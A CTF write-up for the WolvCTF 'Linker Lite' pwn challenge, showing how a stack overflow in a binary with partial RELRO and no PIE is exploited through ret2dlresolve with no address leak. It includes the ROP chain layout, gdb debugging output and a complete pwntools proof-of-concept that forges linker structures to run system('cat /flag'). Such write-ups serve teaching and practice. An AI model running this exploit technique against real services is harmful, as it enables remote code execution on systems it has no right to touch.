---
title: Linker Lite - ret2dlresolve With No Address Leak
tags:
  - ctf
  - pwn
  - ret2dlresolve
  - dynamic-linking
  - plt-got
  - wolvctf
status: complete
updated: 2026-11-22
---

# 08 - Linker Lite

**Service:** `nc linker-lite.wolvctf-2026.kctf.cloud 1337`
**Files:** `dis.tar (10).gz` (and the identical `dis.tar (11).gz`) → `linker-lite`, `libc.so.6`, `ld-linux-x86-64.so.2`
**Flag:** `wctf{n0_le4k_n0_pr0blem_ret2dlresolve}`

> [!abstract] One-line summary
> There is no win function and no output that leaks addresses, so we forge the dynamic linker's own data structures and make `_dl_runtime_resolve` resolve and call `system("cat /flag")` for us.

## 1. Recon

```bash
$ file linker-lite
ELF 64-bit, dynamically linked, not stripped

$ checksec --file=linker-lite
RELRO           STACK CANARY      NX            PIE
Partial RELRO   No canary found   NX enabled    No PIE
```

**Partial RELRO + no PIE** is the textbook prerequisite for ret2dlresolve: the `.got.plt` is still writable and all addresses are fixed.

The archive includes the exact `libc.so.6` and `ld-linux-x86-64.so.2` used by the service - a strong hint that linker internals matter.

## 2. The program

```text
401146  read_full
4011b2  load_plugin
4011d8  main
40121f  g
```

`load_plugin`:

```asm
lea rax, [rbp-0x40]
mov edx, 0x100
call read_full          ; exactly 256 bytes into a 64-byte buffer
```

Overflow offset = `0x40 + 8` = **0x48**.

`main` only prints `plugin-loader v0.1` / `send plugin blob:` and then returns. **No addresses are printed, no "win" function exists.**

`g`:

```asm
401223: pop rdi
401224: pop rsi
401225: pop rdx
401226: ret
```

A three-register pop gadget - exactly what we need for `read(0, dst, len)`.

## 3. Why normal ret2libc fails

To call `system` we would need its address. ASLR randomizes libc's base, and the program prints nothing we could use to compute it. Brute-forcing ASLR is slow and noisy.

**ret2dlresolve** avoids the leak entirely: ask the dynamic linker to resolve `system` at runtime using fake tables we supply.

## 4. Dynamic linking background

When the program calls an imported function like `puts`:

```text
puts@plt:   jmp [got_entry]
            push reloc_index
            jmp PLT0
PLT0:       push [GOT+8]        ; link_map
            jmp _dl_runtime_resolve
```

The linker uses these tables (addresses from `readelf -d`):

| Tag | Address | Purpose |
|---|---|---|
| `DT_SYMTAB` | `0x4003c8` | symbol entries (24 bytes each) |
| `DT_STRTAB` | `0x400470` | symbol name strings |
| `DT_JMPREL` | `0x400558` | relocation entries (24 bytes each) |
| `DT_VERSYM` | `0x4004cc` | symbol versions |

`_dl_runtime_resolve(link_map, reloc_index)` looks up `JMPREL[reloc_index]`, reads the symbol index, finds the name in `STRTAB`, and resolves it. If we control thememory that these tables point to, we control the result.

> [!note] Why partial RELRO is required
> With Full RELRO, the linker resolves everything at startup and the lazy-resolution path is disabled. Here we can still trigger lazy resolution.

## 5. pwntools does the heavy lifting

```python
dl = Ret2dlresolvePayload(elf, symbol='system', args=['cat /flag'], data_addr=0x404500)
```

This builds:

- a fake `Elf64_Sym` with name `"system"`,
- a fake `Elf64_Rela` pointing at that symbol,
- the argument string,
- and computes `reloc_index` so the linker finds our fake relocation.

For this binary pwntools reported:

```text
Symtab: 0x4003c8
Strtab: 0x400470
Jmprel: 0x400558
ElfSym addr: 0x404508
ElfRel addr: 0x404530
Symbol name addr: 0x404500
reloc_index: 0x2a9
payload length: 80 bytes
```

## 6. The two-stage trick

Our overflow writes to the **stack**, but the fake linker structures must live at a **known writable address** (`0x404500`, inside the mapped bss page). We only have one input stream, so:

**Stage 1** (the 256-byte plugin blob) contains a ROP chain that calls:

```text
read(0, 0x404500, 0x100)
```

then continues into the dlresolve chain.

**Stage 2** (sent right after) is the 80-byte `dl.payload`, which `read` places at `0x404500`.

Because `read_full` consumed exactly 256 bytes, the stage-2 bytes stay in the socket buffer and are picked up by our ROP `read`.

## 7. The complete chain

```text
'A' * 0x40                        buffer
'B' * 8                           saved rbp
-- read(0, 0x404500, 0x100) --
pop rdi; pop rsi; pop rdx; ret
0
0x404500
0x100
ret                               <-- alignment for read()
read@plt (0x401040)
-- ret2dlresolve --
pop rdi; pop rsi; pop rdx; ret
0x404548                          &"cat /flag" inside fake data
0xdeadbeef                        junk rsi
0xdeadbeef                        junk rdx
PLT0 (0x401020)
0x2a9                             fake relocation index
padding to 0x100
```

> [!warning] Alignment gotcha
> The extra `ret` is needed **before `read@plt`**, but **not** before `PLT0`. Adding one there over-aligns the stack and `do_system` crashes on `movaps`. I verified both variants locally with gdb; only this combination works.

## 8. Debugging the `movaps` crash

With the wrong alignment, gdb showed:

```text
SIGSEGV in do_system at movaps XMMWORD PTR [rsp], xmm1
rdi = 0x404548  -> "/bin/sh"
```

So the resolver worked and `system` was called - the only problem was stack alignment. Removing one `ret` fixed it.

## 9. Full PoC (working version)

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'warn'
context.binary = elf = ELF('/home/kali/linker-lite', checksec=False)

HOST = 'linker-lite.wolvctf-2026.kctf.cloud'
PORT = 1337

DATA     = 0x404500
POP3     = 0x401223
RET      = 0x401226
READ_PLT = 0x401040
PLT0     = 0x401020

dl = Ret2dlresolvePayload(elf, symbol='system', args=['cat /flag'], data_addr=DATA)

stage  = b'A' * 0x40 + b'B' * 8
stage += p64(POP3) + p64(0) + p64(DATA) + p64(0x100) + p64(RET) + p64(READ_PLT)
stage += p64(POP3) + p64(DATA + 0x48) + p64(0xdeadbeef) + p64(0xdeadbeef)
stage += p64(PLT0) + p64(dl.reloc_index)
stage = stage.ljust(0x100, b'\x00')

io = remote(HOST, PORT)
io.recvuntil(b'send plugin blob:')
io.send(stage)
sleep(0.4)
io.send(dl.payload)
print(io.recvall(timeout=5).decode().strip())
```

## 10. Output

```text
wctf{n0_le4k_n0_pr0blem_ret2dlresolve}
```

> [!tip] Interactive shell vs direct command
> `system("/bin/sh")` worked locally, but through the remote service wrapper the commands typed afterwards were swallowed. Embedding the command in the payload - `system("cat /flag")` - is more robust. The flag was identical either way.

## 11. Lessons

- "No leak" does not mean "no way to call libc". ret2dlresolve is the standard answer when RELRO is partial and the binary is non-PIE.
- A multi-pop gadget (`pop rdi; pop rsi; pop rdx; ret`) is extremely useful for staging reads.
- You can write data to a known address by ROP-calling `read`, then use those addresses later in the same chain.
- Stack alignment must be tuned for each call site; there is no single rule that covers the whole chain.
- If a service wrapper interferes with an interactive shell, put the command in the exploit itself.

## Next

[[09 - No Open Door]] - seccomp blocks `execve` and `open`, but one syscall number was missed.
